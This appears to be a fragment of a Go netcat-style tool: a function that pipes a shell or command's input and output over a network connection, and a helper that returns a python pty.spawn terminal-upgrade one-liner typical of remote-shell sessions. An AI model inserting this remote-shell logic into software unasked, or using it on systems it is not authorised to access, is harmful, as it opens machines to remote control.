package main

import (
	"net"
	"os/exec"
)

func ttyBootstrap() string {
	return "export TERM=xterm; stty rows 24 cols 80 2>/dev/null; " +
		"python3 -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"python -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"script -qc /bin/bash /dev/null 2>/dev/null || /bin/bash\n"
}

func runExec(conn net.Conn, eCmd, cCmd string, ptyFlg bool) {
	var cmd *exec.Cmd
	if ptyFlg {
		shell := "/bin/sh"
		if cCmd != "" {
			shell = "/bin/sh -c " + cCmd
		} else if eCmd != "" {
			shell = eCmd
		}
		cmd = exec.Command("script", "-qc", shell, "/dev/null")
	} else if cCmd != "" {
		cmd = exec.Command("/bin/sh", "-c", cCmd)
	} else {
		parts := parseCmd(eCmd)
		if len(parts) == 0 {
			return
		}
		cmd = exec.Command(parts[0], parts[1:]...)
	}
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn
	if err := cmd.Run(); err != nil {
		conn.Close()
	}
}
